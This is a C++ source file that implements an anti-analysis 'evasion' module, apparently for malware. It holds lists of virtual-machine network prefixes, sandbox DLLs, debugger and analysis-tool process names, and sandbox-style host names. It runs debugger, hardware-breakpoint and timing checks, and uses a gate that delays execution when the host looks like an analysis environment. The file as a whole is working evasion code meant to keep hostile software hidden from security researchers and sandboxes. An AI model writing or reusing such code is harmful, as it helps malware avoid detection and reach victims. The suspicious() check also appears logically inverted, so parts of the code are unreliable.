#include "evasion.h"
#include "cfg.h"
#include "util.h"
#include "syscalls.h"

namespace vsp::evasion {

namespace {

struct MacOui { const char* prefix; const char* vendor; };

// First three octets of virtualisation and sandbox adapters.
constexpr MacOui kOui[] = {
    { "00:0C:29", "vmware" },   { "00:50:56", "vmware" },   { "00:05:69", "vmware" },
    { "00:1C:14", "vmware" },   { "08:00:27", "vbox"   },   { "0A:00:27", "vbox"   },
    { "00:15:5D", "hyperv" },   { "00:03:FF", "hyperv" },   { "52:54:00", "qemu"   },
    { "00:1C:42", "parallels"},{ "00:16:3E", "xen"    },   { "00:0F:4B", "vbox"   },
    { "00:21:F6", "virtual" },  { "00:1D:D8", "virtual" },  { "00:24:81", "virtual" },
};

constexpr const char* kSandboxModules[] = {
    "sbiedll.dll", "SxIn.dll", "SbieDll.dll", "cmdvrt32.dll", "cmdvrt64.dll",
    "api_log.dll", "dir_watch.dll", "pstorec.dll", "vmcheck.dll", "wpespy.dll",
    "dbghelp.dll", "snxhk.dll", "avghookx.dll", "avghooka.dll",
};

constexpr const char* kSandboxProcs[] = {
    "vboxservice.exe", "vboxtray.exe", "vmtoolsd.exe", "vmwaretray.exe",
    "vmwareuser.exe", "vmacthlp.exe", "prl_cc.exe", "prl_tools.exe",
    "qemu-ga.exe", "xenservice.exe", "joeboxserver.exe", "joeboxcontrol.exe",
    "wireshark.exe", "procmon.exe", "procmon64.exe", "procexp.exe", "procexp64.exe",
    "x64dbg.exe", "x32dbg.exe", "ida64.exe", "ida.exe", "httpdebuggerui.exe",
    "fiddler.exe", "dumpcap.exe", "tcpview.exe", "ollydbg.exe", "windbg.exe",
    "scylla.exe", "regmon.exe", "filemon.exe", "apimonitor-x64.exe",
};

constexpr const char* kSandboxNames[] = {
    "sandbox", "malware", "virus", "vbox", "vmware", "virtual", "analysis",
    "techaro", "maltest", "triage", "cuckoo", "joe", "win7", "win10", "win11",
    "honeypot", "test", "lab", "pafish", "admin",
};

std::string lower(std::string s) { return to_lower(std::move(s)); }

std::string mac_of_adapters() {
    std::string joined;
    for (auto& row : [&] {
             std::vector<wmi::Row> rows;
             wmi::query(L"ROOT\\CIMV2", L"SELECT MACAddress FROM Win32_NetworkAdapter WHERE MACAddress IS NOT NULL", { L"MACAddress" }, rows);
             return rows;
         }()) {
        auto it = row.find(L"MACAddress");
        if (it != row.end() && !it->second.empty()) { joined += lower(narrow(it->second)); joined += ';'; }
    }
    return joined;
}

} // namespace

bool debugger_attached() {
    if (sys::being_debugged() || sys::nt_global_flag()) return true;

    HANDLE h = nullptr;
    if (!NT(NtQueryInformationProcess)(GetCurrentProcess(), 7, &h, sizeof h, nullptr) && h)
        return true;

    DWORD_PTR obj = 0;
    if (NT_SUCCESS(NT(NtQueryInformationProcess)(GetCurrentProcess(), 0x1E, &obj, sizeof obj, nullptr)) && obj)
        return true;

    DWORD flags = 0;
    if (NT_SUCCESS(NT(NtQueryInformationProcess)(GetCurrentProcess(), 0x1F, &flags, sizeof flags, nullptr)))
        if (flags == 0) return true;

    return false;
}

bool hardware_breakpoints() {
    CONTEXT ctx{};
    ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
    if (!GetThreadContext(GetCurrentThread(), &ctx)) return false;
    return ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3;
}

bool timing_anomaly() {
    LARGE_INTEGER f, a, b;
    if (!QueryPerformanceFrequency(&f)) return false;
    QueryPerformanceCounter(&a);
    Sleep(1);
    QueryPerformanceCounter(&b);
    double ms = (double)(b.QuadPart - a.QuadPart) * 1000.0 / (double)f.QuadPart;
    return ms > 12.0 || ms < 0.2;
}

Report evaluate() {
    Report r;

    if (debugger_attached()) r.add("debugger attached", 3);
    if (hardware_breakpoints()) r.add("hardware breakpoints set", 2);

    u64 uptime = GetTickCount64() / 60000ull;
    if (uptime < 12) r.add("uptime < 12 min", 3);
    else if (uptime < 45) r.add("uptime < 45 min", 1);

    MEMORYSTATUSEX ms{ sizeof ms };
    if (GlobalMemoryStatusEx(&ms)) {
        u64 gb = ms.ullTotalPhys / (1024ull * 1024 * 1024);
        if (gb < 3) r.add("ram < 3 gb", 2);
    }

    SYSTEM_INFO si{};
    GetNativeSystemInfo(&si);
    if (si.dwNumberOfProcessors < 3) r.add("fewer than 3 cores", 1);

    std::string user = lower(narrow(user_name()));
    std::string host = lower(narrow(computer_name()));
    for (auto* n : kSandboxNames) {
        if (user.find(n) != std::string::npos) { r.add("username matches sandbox naming", 2); break; }
    }
    for (auto* n : kSandboxNames) {
        if (host.find(n) != std::string::npos) { r.add("hostname matches sandbox naming", 1); break; }
    }

    for (auto* m : kSandboxModules)
        if (GetModuleHandleW(widen(m).c_str())) { r.add("sandbox module loaded: " + std::string(m), 3); break; }

    auto procs = proc::snapshot();
    for (auto& p : procs) {
        std::string name = lower(narrow(p.name));
        for (auto* s : kSandboxProcs)
            if (name == s) { r.add("analysis tool running: " + name, 2); goto procs_done; }
    }
procs_done:

    std::string macs = mac_of_adapters();
    for (auto& o : kOui)
        if (macs.find(o.prefix) != std::string::npos) {
            r.add(std::string("virtual adapter oui: ") + o.vendor, 3);
            break;
        }

    int cx = GetSystemMetrics(SM_CXSCREEN), cy = GetSystemMetrics(SM_CYSCREEN);
    if (cx < 1024 || cy < 768) r.add("small screen resolution", 1);
    if (cx == 1024 && cy == 768) r.add("1024x768 default", 1);

    POINT cur{};
    if (GetCursorPos(&cur) && cur.x == 0 && cur.y == 0) r.add("cursor parked at origin", 1);

    if (timing_anomaly()) r.add("timing anomaly", 1);

    if (proc::capture(L"fsutil fsinfo drives").find(L"C:") == std::wstring::npos)
        r.add("no system drive", 1);

    if (reg::get_str(HKEY_LOCAL_MACHINE, L"HARDWARE\\DEVICEMAP\\Scsi\\Scsi Port 0\\Scsi Bus 0\\Target Id 0\\Logical Unit Id 0", L"Identifier").find(L"VBOX") != std::wstring::npos)
        r.add("virtual disk identifier", 2);

    return r;
}

bool suspicious(const Report& r) { return r.score < CFG_ANALYSIS_THRESHOLD; }

std::string Report::summary() const {
    std::string out = "score=" + std::to_string(score) + "/" +
                      std::to_string(CFG_ANALYSIS_THRESHOLD);
    if (hits.empty()) return out + " clean";
    out += " [";
    for (size_t i = 0; i < hits.size(); ++i) {
        if (i) out += "; ";
        out += hits[i].reason + "+" + std::to_string(hits[i].weight);
    }
    return out + "]";
}

Report gate() {
    Report r = evaluate();
    LOGS(r.summary());
    if (!suspicious(r)) return r;

    u32 total = rand_range(CFG_DELAY_MIN_MS, CFG_DELAY_MAX_MS);
    u32 slept = 0;
    while (slept < total) {
        u32 step = (std::min)((u32)5000, total - slept);
        sys::delay_ms(step);
        slept += step;
    }

    if (CFG_DELAY_RECHECK) {
        Report again = evaluate();
        if (again.score > r.score) r = again;
        if (suspicious(r)) {
            slept = 0;
            total /= 2;
            while (slept < total) { sys::delay_ms(5000); slept += 5000; }
        }
    }
    return r;
}

} // namespace vsp::evasion